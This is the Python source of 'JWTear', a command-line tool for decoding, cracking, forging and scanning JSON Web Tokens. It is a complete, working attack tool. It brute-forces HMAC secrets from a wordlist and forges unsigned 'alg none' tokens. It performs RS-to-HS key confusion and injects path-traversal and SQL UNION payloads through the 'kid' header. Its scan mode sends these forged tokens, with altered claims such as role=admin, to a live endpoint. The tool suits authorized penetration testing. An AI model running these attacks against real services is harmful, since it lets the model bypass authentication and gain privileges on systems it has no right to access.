#!/usr/bin/env python3
"""JWTear: decode, crack, forge and attack JSON Web Tokens.

Subcommands
  decode  show a token's header and claims, with warnings
  crack   find a weak HMAC secret with a wordlist
  forge   build a modified token (new claims, alg none, key confusion, kid, known secret)
  scan    send attack tokens to an endpoint and report which ones it accepts

Standard library only. Only test applications you own or are authorized to test.
"""
import argparse
import base64
import hashlib
import hmac
import json
import os
import ssl
import sys
import time
import urllib.error
import urllib.request

__version__ = "1.0.0"

HMAC_ALGS = {"HS256": hashlib.sha256, "HS384": hashlib.sha384, "HS512": hashlib.sha512}
SENSITIVE_CLAIMS = {"password", "passwd", "pwd", "secret", "ssn", "card", "cc", "pin", "api_key", "apikey", "private_key"}
DEFAULT_WORDLIST = os.path.join(os.path.dirname(os.path.abspath(__file__)), "wordlists", "jwt-secrets.txt")
SEVERITY_ORDER = {"critical": 0, "high": 1, "medium": 2, "low": 3, "info": 4}


# ---------------------------------------------------------------- encoding

def b64url_decode(part):
    return base64.urlsafe_b64decode(part + "=" * (-len(part) % 4))


def b64url_encode(data):
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def encode_json(obj):
    return b64url_encode(json.dumps(obj, separators=(",", ":")).encode())


class Token:
    def __init__(self, raw):
        raw = raw.strip()
        if raw.lower().startswith("bearer "):
            raw = raw[7:].strip()
        parts = raw.split(".")
        if len(parts) != 3:
            raise ValueError("a JWT has three dot-separated parts (header.payload.signature)")
        self.raw = raw
        self.header_b64, self.payload_b64, self.signature_b64 = parts
        try:
            self.header = json.loads(b64url_decode(self.header_b64))
            self.payload = json.loads(b64url_decode(self.payload_b64))
        except (ValueError, json.JSONDecodeError) as e:
            raise ValueError(f"header or payload is not valid base64url JSON: {e}") from e

    @property
    def alg(self):
        return str(self.header.get("alg", ""))

    @property
    def signing_input(self):
        return f"{self.header_b64}.{self.payload_b64}".encode()

    @property
    def signature(self):
        return b64url_decode(self.signature_b64) if self.signature_b64 else b""


def build(header, payload, key=None, alg=None):
    """Encode a token. alg 'none' gives an empty signature; HS* signs with key (bytes)."""
    header = dict(header)
    if alg:
        header["alg"] = alg
    signing_input = f"{encode_json(header)}.{encode_json(payload)}"
    algo = str(header.get("alg", ""))
    if algo.lower() == "none":
        return signing_input + "."
    if algo not in HMAC_ALGS:
        raise ValueError(f"can only sign HS256, HS384 or HS512, not {algo}")
    sig = hmac.new(key or b"", signing_input.encode(), HMAC_ALGS[algo]).digest()
    return f"{signing_input}.{b64url_encode(sig)}"


def tampered_signature(token):
    """The signature with one bit flipped in its decoded bytes. Editing the base64 text instead is
    unreliable: the last character carries padding bits, so some edits decode to the same signature."""
    sig = bytearray(token.signature or b"\x00" * 32)
    sig[0] ^= 0x01
    return b64url_encode(bytes(sig))


def verify_hmac(token, key):
    if token.alg not in HMAC_ALGS:
        return False
    expected = hmac.new(key, token.signing_input, HMAC_ALGS[token.alg]).digest()
    return hmac.compare_digest(expected, token.signature)


# ---------------------------------------------------------------- JWK -> PEM (for key confusion)

def _der_len(n):
    if n < 0x80:
        return bytes([n])
    out = n.to_bytes((n.bit_length() + 7) // 8, "big")
    return bytes([0x80 | len(out)]) + out


def _der(tag, body):
    return bytes([tag]) + _der_len(len(body)) + body


def _der_int(value):
    raw = value.to_bytes(max(1, (value.bit_length() + 7) // 8), "big")
    if raw[0] & 0x80:
        raw = b"\x00" + raw
    return _der(0x02, raw)


def rsa_jwk_to_pem(jwk):
    """RSA public JWK (n, e) to a SubjectPublicKeyInfo PEM, byte-for-byte like OpenSSL writes it."""
    n = int.from_bytes(b64url_decode(jwk["n"]), "big")
    e = int.from_bytes(b64url_decode(jwk["e"]), "big")
    rsa_key = _der(0x30, _der_int(n) + _der_int(e))
    algorithm = _der(0x30, bytes.fromhex("06092a864886f70d010101") + b"\x05\x00")  # rsaEncryption, NULL
    spki = _der(0x30, algorithm + _der(0x03, b"\x00" + rsa_key))
    body = base64.b64encode(spki).decode()
    lines = [body[i:i + 64] for i in range(0, len(body), 64)]
    return ("-----BEGIN PUBLIC KEY-----\n" + "\n".join(lines) + "\n-----END PUBLIC KEY-----\n").encode()


def key_confusion_candidates(pem):
    """Servers differ in how they read the PEM file, so try the common byte variants."""
    pem = pem.replace(b"\r\n", b"\n")
    stripped = pem.strip()
    return list(dict.fromkeys([pem, stripped, stripped + b"\n", pem.replace(b"\n", b"\r\n")]))


# ---------------------------------------------------------------- analysis

def findings_for(token):
    """Static checks on a decoded token: [(severity, message)]."""
    out = []
    alg = token.alg
    if alg.lower() == "none":
        out.append(("critical", "alg is 'none': the token is unsigned."))
    elif alg in HMAC_ALGS:
        out.append(("info", f"{alg} uses a shared secret; try 'crack' to test it against a wordlist."))
    elif alg[:2] in ("RS", "PS", "ES"):
        out.append(("info", f"{alg} is asymmetric; if you have the public key, 'scan --pubkey' tests RS-to-HS key confusion."))
    now = time.time()
    exp, iat, nbf = token.payload.get("exp"), token.payload.get("iat"), token.payload.get("nbf")
    if exp is None:
        out.append(("medium", "No 'exp' claim: the token never expires."))
    elif isinstance(exp, (int, float)):
        if exp < now:
            out.append(("info", f"Expired {int(now - exp)} seconds ago."))
        lifetime = exp - (iat if isinstance(iat, (int, float)) else now)
        if lifetime > 7 * 86400:
            out.append(("low", f"Long lifetime: about {int(lifetime // 86400)} days."))
    if isinstance(nbf, (int, float)) and nbf > now:
        out.append(("info", "Not valid yet ('nbf' is in the future)."))
    for key in ("jku", "x5u"):
        if key in token.header:
            out.append(("medium", f"Header '{key}' points to {token.header[key]}: test whether the server fetches keys from URLs you control."))
    if "kid" in token.header:
        out.append(("info", f"Header 'kid' = {token.header['kid']!r}: 'scan' tests it for path traversal and SQL injection."))
    leaked = sorted(k for k in token.payload if k.lower() in SENSITIVE_CLAIMS)
    if leaked:
        out.append(("high", f"Sensitive-looking claims in a readable payload: {', '.join(leaked)}."))
    return out


def crack(token, wordlist, report_every=0):
    """Return the secret if a wordlist entry verifies the signature, else None."""
    if token.alg not in HMAC_ALGS:
        raise ValueError(f"crack works on HS256/384/512 tokens, this one is {token.alg or 'unsigned'}")
    digest, signing_input, target = HMAC_ALGS[token.alg], token.signing_input, token.signature
    tried = 0
    with open(wordlist, "rb") as fh:
        for line in fh:
            candidate = line.rstrip(b"\r\n")
            tried += 1
            if hmac.compare_digest(hmac.new(candidate, signing_input, digest).digest(), target):
                return candidate.decode(errors="replace"), tried
            if report_every and tried % report_every == 0:
                print(f"  ... {tried} tried", file=sys.stderr)
    return None, tried


def parse_claim(assignment):
    key, sep, value = assignment.partition("=")
    if not sep:
        raise ValueError(f"--set expects claim=value, got {assignment!r}")
    try:
        return key, json.loads(value)       # numbers, true/false, null, objects
    except json.JSONDecodeError:
        return key, value                   # plain strings


# ---------------------------------------------------------------- HTTP

class Target:
    def __init__(self, url, method="GET", header="Authorization: Bearer {token}", cookie=None,
                 data=None, timeout=10, insecure=False):
        self.url, self.method, self.header, self.cookie = url, method.upper(), header, cookie
        self.data = data.encode() if data else None
        self.timeout = timeout
        self.ctx = ssl._create_unverified_context() if insecure else None
        self.sent = 0

    def send(self, token):
        """Return (status, body length). token None sends no credentials."""
        req = urllib.request.Request(self.url, data=self.data, method=self.method)
        req.add_header("User-Agent", f"JWTear/{__version__}")
        if self.data:
            req.add_header("Content-Type", "application/json")
        if token is not None:
            if self.cookie:
                req.add_header("Cookie", f"{self.cookie}={token}")
            else:
                name, _, value = self.header.partition(":")
                req.add_header(name.strip(), value.strip().replace("{token}", token))
        self.sent += 1
        try:
            with urllib.request.urlopen(req, timeout=self.timeout, context=self.ctx) as resp:
                return resp.status, len(resp.read())
        except urllib.error.HTTPError as e:
            return e.code, len(e.read() or b"")


def fetch_jwks_pem(url, insecure=False):
    ctx = ssl._create_unverified_context() if insecure else None
    with urllib.request.urlopen(url, timeout=10, context=ctx) as resp:
        jwks = json.loads(resp.read())
    for jwk in jwks.get("keys", [jwks]):
        if jwk.get("kty") == "RSA":
            return rsa_jwk_to_pem(jwk)
    raise ValueError("no RSA key in the JWKS")


# ---------------------------------------------------------------- scan

def scan(token, target, pubkey=None, wordlist=DEFAULT_WORDLIST, secret=None, claims=None):
    """Run every applicable attack against target; return a list of result dicts."""
    results = []
    payload = dict(token.payload, **(claims or {}))

    def record(attack, severity, accepted, detail, status=None):
        results.append({"attack": attack, "severity": severity if accepted else "none",
                        "accepted": accepted, "status": status, "detail": detail})

    base_status, _ = target.send(token.raw)
    anon_status, _ = target.send(None)
    print(f"[*] Baseline: valid token -> HTTP {base_status}, no token -> HTTP {anon_status}")
    if base_status >= 400:
        print("[!] The endpoint rejects the original token (expired, or wrong header/cookie?). "
              "Results below would be meaningless; fix the request first.")
        return results
    if anon_status == base_status:
        record("no token at all", "high", True, "The endpoint answers the same without any token.", anon_status)
        return results

    def try_token(attack, severity, forged, detail):
        status, _ = target.send(forged)
        accepted = status == base_status
        record(attack, severity, accepted, detail if accepted else "rejected", status)
        mark = "ACCEPTED" if accepted else "rejected"
        print(f"  [{mark:>8}] {attack} (HTTP {status})")
        return accepted

    # 1. is the signature checked at all?
    try_token("invalid signature", "critical", f"{token.header_b64}.{token.payload_b64}.{tampered_signature(token)}",
              "The server does not verify signatures: any claims can be forged.")

    # 2. alg none, in the spellings that slipped past real libraries
    for variant in ("none", "None", "NONE", "nOnE"):
        if try_token(f"alg={variant}", "critical", build(token.header, payload, alg=variant),
                     f"The server accepts unsigned tokens with alg '{variant}'."):
            break

    # 3. weak HMAC secret
    if token.alg in HMAC_ALGS and not secret and wordlist and os.path.exists(wordlist):
        found, tried = crack(token, wordlist)
        if found is not None:
            secret = found
            print(f"  [ CRACKED] HMAC secret is {found!r} ({tried} candidates tried)")
            forged = build(token.header, payload, secret.encode())
            try_token("weak HMAC secret", "critical", forged,
                      f"The signing secret is {found!r}, found in the wordlist: anyone can mint valid tokens.")
        else:
            record("weak HMAC secret", "high", False, f"not in the wordlist ({tried} tried)")
            print(f"  [rejected] weak HMAC secret: not among {tried} candidates")

    # 4. RS/ES -> HS key confusion
    if token.alg[:2] in ("RS", "PS", "ES"):
        if pubkey:
            for i, key in enumerate(key_confusion_candidates(pubkey)):
                hs = {"RS256": "HS256", "RS384": "HS384", "RS512": "HS512"}.get(token.alg, "HS256")
                if try_token(f"key confusion {token.alg}->{hs} (variant {i + 1})", "critical",
                             build(token.header, payload, key, alg=hs),
                             "The server verifies HS* tokens with its RSA public key as the HMAC secret."):
                    break
        else:
            record("key confusion", "critical", False, "skipped: pass --pubkey FILE or --jwks URL")
            print("  [ skipped] key confusion: needs --pubkey or --jwks")

    # 5. kid injection: path traversal to an empty file, and SQL injection returning a chosen key
    kid_attacks = [
        ("kid path traversal to /dev/null", "../../../../../../../../dev/null", b""),
        ("kid SQL injection", "x' UNION SELECT 'jwtear' -- ", b"jwtear"),
    ]
    for name, kid, key in kid_attacks:
        header = dict(token.header, kid=kid)
        alg = token.alg if token.alg in HMAC_ALGS else "HS256"
        try_token(name, "critical", build(header, payload, key, alg=alg),
                  f"The server takes the signing key from the 'kid' header ({kid!r}).")

    # 6. expiry, when we can sign
    if secret is not None and token.alg in HMAC_ALGS:
        expired = dict(payload, exp=int(time.time()) - 3600, iat=int(time.time()) - 7200)
        try_token("expired token", "medium", build(token.header, expired, secret.encode()),
                  "The server accepts a token that expired an hour ago.")

    return results


# ---------------------------------------------------------------- CLI

def print_token(token):
    print("Header:")
    print(json.dumps(token.header, indent=2))
    print("Payload:")
    payload = dict(token.payload)
    print(json.dumps(payload, indent=2))
    for claim in ("iat", "nbf", "exp"):
        if isinstance(payload.get(claim), (int, float)):
            print(f"  {claim}: {time.strftime('%Y-%m-%d %H:%M:%S UTC', time.gmtime(payload[claim]))}")
    notes = findings_for(token)
    if notes:
        print("Findings:")
        for severity, message in sorted(notes, key=lambda n: SEVERITY_ORDER[n[0]]):
            print(f"  [{severity:>8}] {message}")


def main(argv=None):
    parser = argparse.ArgumentParser(prog="jwtear", description="Decode, crack, forge and attack JWTs. "
                                     "Only test applications you are authorized to test.")
    parser.add_argument("--version", action="version", version=f"JWTear {__version__}")
    sub = parser.add_subparsers(dest="command", required=True)

    p = sub.add_parser("decode", help="show header, claims and warnings")
    p.add_argument("token")

    p = sub.add_parser("crack", help="find a weak HMAC secret with a wordlist")
    p.add_argument("token")
    p.add_argument("-w", "--wordlist", default=DEFAULT_WORDLIST, help="one secret per line (default: bundled list)")

    p = sub.add_parser("forge", help="build a modified token")
    p.add_argument("token")
    p.add_argument("--set", action="append", default=[], metavar="CLAIM=VALUE", help="set or replace a claim (repeatable)")
    p.add_argument("--alg", help="new alg, e.g. none or HS256")
    p.add_argument("--secret", help="HMAC secret to sign with")
    p.add_argument("--pubkey", help="RSA public key PEM: sign HS256 with it (key confusion)")
    p.add_argument("--kid", help="set the kid header")

    p = sub.add_parser("scan", help="send attack tokens to an endpoint")
    p.add_argument("token")
    p.add_argument("--url", required=True, help="endpoint that requires the token")
    p.add_argument("--method", default="GET")
    p.add_argument("--data", help="JSON request body")
    p.add_argument("--header", default="Authorization: Bearer {token}", help="where the token goes (default: %(default)s)")
    p.add_argument("--cookie", help="send the token in this cookie instead of a header")
    p.add_argument("--pubkey", help="server's RSA public key PEM, for key confusion")
    p.add_argument("--jwks", help="URL of the server's JWKS, for key confusion")
    p.add_argument("-w", "--wordlist", default=DEFAULT_WORDLIST)
    p.add_argument("--secret", help="known HMAC secret (skips cracking)")
    p.add_argument("--set", action="append", default=[], metavar="CLAIM=VALUE", help="claims to change in attack tokens, e.g. role=admin")
    p.add_argument("--insecure", action="store_true", help="do not verify TLS certificates (lab targets only)")
    p.add_argument("-o", "--output", help="write results as JSON")

    args = parser.parse_args(argv)
    try:
        token = Token(args.token)
    except ValueError as e:
        parser.error(str(e))

    if args.command == "decode":
        print_token(token)
        return 0

    if args.command == "crack":
        print(f"[*] {token.alg} token, wordlist {args.wordlist}")
        found, tried = crack(token, args.wordlist, report_every=100000)
        if found is None:
            print(f"[-] Not found ({tried} candidates).")
            return 1
        print(f"[+] Secret found after {tried} candidates: {found}")
        return 0

    if args.command == "forge":
        payload = dict(token.payload)
        for assignment in args.set:
            k, v = parse_claim(assignment)
            payload[k] = v
        header = dict(token.header)
        if args.kid is not None:
            header["kid"] = args.kid
        if args.pubkey:
            with open(args.pubkey, "rb") as fh:
                print(build(header, payload, key_confusion_candidates(fh.read())[0], alg=args.alg or "HS256"))
        elif args.secret is not None:
            print(build(header, payload, args.secret.encode(), alg=args.alg or (token.alg if token.alg in HMAC_ALGS else "HS256")))
        elif (args.alg or "").lower() == "none":
            print(build(header, payload, alg=args.alg))
        else:
            parser.error("forge needs --secret, --pubkey or --alg none")
        return 0

    # scan
    pubkey = None
    if args.pubkey:
        with open(args.pubkey, "rb") as fh:
            pubkey = fh.read()
    elif args.jwks:
        pubkey = fetch_jwks_pem(args.jwks, args.insecure)
    claims = dict(parse_claim(a) for a in args.set)
    target = Target(args.url, args.method, args.header, args.cookie, args.data, insecure=args.insecure)
    print(f"[*] Scanning {args.url} with a {token.alg} token")
    results = scan(token, target, pubkey, args.wordlist, args.secret, claims)
    accepted = [r for r in results if r["accepted"]]
    print(f"[*] {target.sent} requests, {len(accepted)} attack(s) accepted")
    for r in sorted(accepted, key=lambda r: SEVERITY_ORDER[r["severity"]]):
        print(f"  [{r['severity'].upper():>8}] {r['attack']}: {r['detail']}")
    if args.output:
        with open(args.output, "w", encoding="utf-8") as fh:
            json.dump({"url": args.url, "alg": token.alg, "results": results}, fh, indent=2)
        print(f"[*] Saved to {args.output}")
    return 1 if accepted else 0


if __name__ == "__main__":
    sys.exit(main())
